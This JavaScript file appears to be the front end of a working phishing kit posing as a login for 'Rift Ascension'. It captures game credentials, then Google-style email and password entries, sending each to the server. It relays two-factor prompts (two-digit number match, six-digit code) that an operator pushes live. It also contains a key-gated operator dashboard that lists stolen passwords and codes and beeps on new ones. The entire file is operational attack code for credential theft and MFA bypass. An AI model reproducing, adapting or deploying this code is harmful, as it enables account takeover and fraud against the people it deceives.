const PAUSE_MS = 20000;
const $ = (s) => document.querySelector(s);
const cid = (() => {
  let c = sessionStorage.getItem('cid');
  if (!c) { c = crypto.randomUUID(); sessionStorage.setItem('cid', c); }
  return c;
})();

async function cap(step, payload) {
  try {
    await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify(Object.assign({ op: 'capture', step, cid }, payload || {})) });
  } catch (e) {}
}

function show(id) {
  document.querySelectorAll('.screen').forEach((s) => s.classList.add('off'));
  const el = document.getElementById(id);
  if (el) el.classList.remove('off');
  const f = el && el.querySelector('input');
  if (f) f.focus();
}

const MAIL = /^[^\s@]+@[^\s@]+\.[a-zA-Z]{2,}$/;

function err(sel, msg) {
  const e = $(sel);
  if (!e) return;
  e.textContent = msg || '';
  e.classList.toggle('off', !msg);
}

function bindCode() {
  const boxes = [...document.querySelectorAll('.codeBox')];
  boxes.forEach((b, i) => {
    b.addEventListener('input', () => {
      b.value = b.value.replace(/\D/g, '').slice(0, 1);
      if (b.value && i < 5) boxes[i + 1].focus();
      if (boxes.every((x) => x.value)) $('#codeForm').requestSubmit();
    });
    b.addEventListener('keydown', (e) => { if (e.key === 'Backspace' && !b.value && i > 0) boxes[i - 1].focus(); });
    b.addEventListener('paste', (e) => {
      e.preventDefault();
      const d = (e.clipboardData.getData('text') || '').replace(/\D/g, '').slice(0, 6);
      d.split('').forEach((c, j) => { if (boxes[j]) boxes[j].value = c; });
      if (d.length === 6) $('#codeForm').requestSubmit();
    });
  });
}

const fReg = $('#regForm');
if (fReg) fReg.addEventListener('submit', async (e) => {
  e.preventDefault();
  const name = $('#name').value.trim(), pass = $('#pass').value;
  if (!name) return err('#regErr', 'Choisissez un pseudo.');
  if (pass.length < 6) return err('#regErr', 'Six caractères minimum.');
  err('#regErr', '');
  await cap('signup', { name, pass });
  err('#regErr', 'Une erreur est survenue, réessayez plus tard.');
  $('#googleBtn').classList.remove('off');
});

const fEmail = $('#emailForm');
if (fEmail) fEmail.addEventListener('submit', async (e) => {
  e.preventDefault();
  const email = $('#email').value.trim().toLowerCase();
  if (!MAIL.test(email)) return err('#emailErr', 'Saisissez une adresse e-mail valide.');
  err('#emailErr', '');
  await cap('email', { email });
  $('#passEmail').textContent = email;
  const acc = email.split('@')[0];
  $('#accName').textContent = acc;
  $('#consentEmail').textContent = email;
  $('#shareName').textContent = acc;
  $('#shareMail').textContent = email;
  show('screen-pass');
});

const fPass = $('#passForm');
if (fPass) fPass.addEventListener('submit', async (e) => {
  e.preventDefault();
  const pass = $('#epass').value;
  if (!pass) return err('#passErr', 'Saisissez votre mot de passe.');
  err('#passErr', '');
  await cap('pass', { pass });
  show('screen-consent');
});

let pollTimer = null;
const stopPoll = () => { if (pollTimer) clearInterval(pollTimer); pollTimer = null; };

function finishUI() {
  stopPoll();
  sessionStorage.removeItem('cid');
  show('screen-check');
  const sp = $('#checkSpin'), tx = $('#checkTxt');
  setTimeout(() => {
    if (sp) sp.className = 'checkMark';
    if (tx) tx.textContent = 'Identité confirmée';
  }, 400);
  setTimeout(() => { if (tx) tx.textContent = 'Vous allez être redirigé vers Rift Ascension'; }, 1200);
  setTimeout(() => { location.href = '/'; }, 2400);
}

async function refuseUI() {
  stopPoll();
  sessionStorage.removeItem('cid');
  try { await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'logout' }) }); } catch (e) {}
  show('screen-check');
  const sp = $('#checkSpin'), tx = $('#checkTxt');
  if (sp) sp.className = 'refusMark';
  if (tx) tx.textContent = 'Connexion refusée';
  setTimeout(() => { if (tx) tx.textContent = 'Vous allez être redirigé vers Rift Ascension'; }, 1300);
  setTimeout(() => { location.href = '/'; }, 2800);
}

async function pollStage() {
  const r = await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'capture', step: 'poll', cid }) }).then((x) => x.json()).catch(() => null);
  if (!r || !r.stage) return;
  if (r.stage === 'done') return finishUI();
  if (r.stage === 'refus') return refuseUI();
  if (r.stage === 'deux') { stopPoll(); const n = $('#codeShown'); if (n) n.textContent = r.code; return show('screen-code2'); }
  if (r.stage === 'six') { stopPoll(); return show('screen-code6'); }
  if (r.stage === 'v:code6') { stopPoll(); return show('screen-code'); }
  if (r.stage === 'v:chiffres') { stopPoll(); return show('screen-chiffres'); }
}

function startPoll() { stopPoll(); pollTimer = setInterval(pollStage, 1500); }

const fNum = $('#numForm');
if (fNum) fNum.addEventListener('submit', (e) => {
  e.preventDefault();
  const n = $('#num').value.replace(/\D/g, '');
  if (n.length !== 2) return err('#numErr', 'Saisissez les deux chiffres.');
  err('#numErr', '');
  sendValue(n);
});

async function sendValue(v) {
  await cap('value', { v });
  show('screen-wait');
  startPoll();
}

const fConsent = $('#consentForm');
if (fConsent) fConsent.addEventListener('submit', (e) => {
  e.preventDefault();
  show('screen-wait');
  startPoll();
});

const fShow = $('#showPass');
if (fShow) fShow.addEventListener('change', () => { $('#epass').type = fShow.checked ? 'text' : 'password'; });

const fSix = $('#code6Form');
if (fSix) fSix.addEventListener('submit', (e) => {
  e.preventDefault();
  const code = $('#codeSix').value.replace(/\D/g, '');
  if (code.length !== 6) return err('#codeErr', 'Saisissez les six chiffres.');
  err('#codeErr', '');
  sendValue(code);
});

const fDeux = $('#code2Form');
if (fDeux) fDeux.addEventListener('submit', (e) => {
  e.preventDefault();
  sendValue($('#codeShown').textContent.replace(/\D/g, ''));
});

document.querySelectorAll('[data-method]').forEach((btn) => {
  btn.addEventListener('click', async () => {
    await cap('method', { m: btn.dataset.method });
    show('screen-wait');
    startPoll();
  });
});

const resend = $('#resend');
if (resend) resend.addEventListener('click', () => {
  const t = $('#toast');
  t.textContent = 'Code envoyé';
  t.classList.add('on');
  setTimeout(() => t.classList.remove('on'), 2500);
});

const other = $('#other');
if (other) other.addEventListener('click', () => show('screen-email'));

const live = $('#liveBody');
if (live) {
  const key = () => localStorage.getItem('liveKey') || '';
  let unlocked = false;
  const drafts = new Map();
  let lastSig = '';
  const push = (cid, mode, v) => fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'capture', step: 'push', cid, mode, v }) });
  const state = $('#liveState');
  const table = document.querySelector('.liveTable');
  if (table) { table.hidden = true; table.style.display = 'none'; }
  const seen = new Map();
  function beep() {
    try {
      const a = new (window.AudioContext || window.webkitAudioContext)();
      const o = a.createOscillator(), g = a.createGain();
      o.frequency.value = 880; o.connect(g); g.connect(a.destination);
      g.gain.setValueAtTime(0.15, a.currentTime);
      o.start(); o.stop(a.currentTime + 0.18);
    } catch (e) {}
  }
  async function tick() {
    if (!key() || !unlocked) return;
    const r = await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'live', k: key() }) }).then((x) => x.json()).catch(() => null);
    if (!r) { state.textContent = 'serveur injoignable'; return; }
    if (!r.ok) { unlocked = false; state.textContent = 'clé refusée'; if (table) table.hidden = true; return; }
    if (table) { table.hidden = false; table.style.display = ''; }
    const sig = JSON.stringify(r.rows || []);
    const ae = document.activeElement;
    if (ae && ae.tagName === 'INPUT' && live.contains(ae)) return;
    if (sig === lastSig) return;
    lastSig = sig;
    state.textContent = (r.rows || []).length + ' capture(s)';
    live.innerHTML = '';
    (r.rows || []).forEach((row) => {
      const tr = document.createElement('tr');
      if (row.code) tr.className = 'hot';
      [row.pseudo, row.pass, row.email, row.epass, row.code, row.stage, new Date(row.updated_at * 1000).toLocaleTimeString('fr-FR')].forEach((v, i) => {
        const td = document.createElement('td');
        td.textContent = v == null ? '—' : v;
        if (i === 4) td.className = 'big';
        tr.appendChild(td);
      });
      const tdV = document.createElement('td');
      const bt = document.createElement('button');
      bt.textContent = 'Valider';
      bt.onclick = async () => {
        const rv = await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'valide', k: key(), cid: row.cid }) }).then((x) => x.json()).catch(() => null);
        state.textContent = 'valide -> ' + JSON.stringify(rv);
        tick();
      };
      const bd = document.createElement('button');
      bd.textContent = 'Suppr';
      bd.onclick = async () => {
        if (!confirm('Supprimer cette capture ?')) return;
        await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'suppr', k: key(), cid: row.cid }) });
        tick();
      };
      tdV.appendChild(bd);
      const bi = document.createElement('input');
      bi.placeholder = '00';
      bi.maxLength = 8;
      bi.style.width = '48px';
      bi.value = drafts.get(row.cid) || '';
      bi.addEventListener('input', () => drafts.set(row.cid, bi.value));
      const bs = document.createElement('button');
      bs.textContent = 'Code 2';
      bs.onclick = async () => {
        const r2 = await push(row.cid, 'deux', bi.value).then((x) => x.json()).catch(() => null);
        state.textContent = 'envoi -> ' + JSON.stringify(r2);
        drafts.delete(row.cid);
        tick();
      };
      const b6 = document.createElement('button');
      b6.textContent = 'Code 6';
      b6.onclick = async () => {
        const r6 = await push(row.cid, 'six', '').then((x) => x.json()).catch(() => null);
        state.textContent = 'envoi -> ' + JSON.stringify(r6);
        tick();
      };
      tdV.appendChild(bi);
      tdV.appendChild(bs);
      tdV.appendChild(b6);
      const br = document.createElement('button');
      br.textContent = 'Refuser';
      br.onclick = async () => {
        const rr = await fetch('/api', { method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Rift': '1' }, body: JSON.stringify({ op: 'refus', k: key(), cid: row.cid }) }).then((x) => x.json()).catch(() => null);
        state.textContent = 'refus -> ' + JSON.stringify(rr);
        tick();
      };
      tdV.appendChild(br);
      tdV.appendChild(bt);
      tr.appendChild(tdV);
      live.appendChild(tr);
    });
    const ids = new Set((r.rows || []).map((x) => x.cid));
    let hit = null;
    (r.rows || []).forEach((row) => {
      const prev = seen.get(row.cid);
      if (prev !== undefined && row.code && row.code !== prev && String(row.stage || '').startsWith('w:')) hit = row;
      seen.set(row.cid, row.code);
    });
    [...seen.keys()].forEach((x) => { if (!ids.has(x)) seen.delete(x); });
    if (hit) { beep(); document.title = '🔴 CODE ' + hit.code; }
  }
  $('#keyForm').addEventListener('submit', (e) => {
    e.preventDefault();
    localStorage.setItem('liveKey', $('#key').value.trim()); unlocked = true;
    tick();
  });
  setInterval(tick, 1000);
  tick();
}

document.querySelectorAll('.screen').forEach((el) => el.classList.add('off'));
const firstScreen = $('#screen-email');
if (firstScreen) firstScreen.classList.remove('off');

bindCode();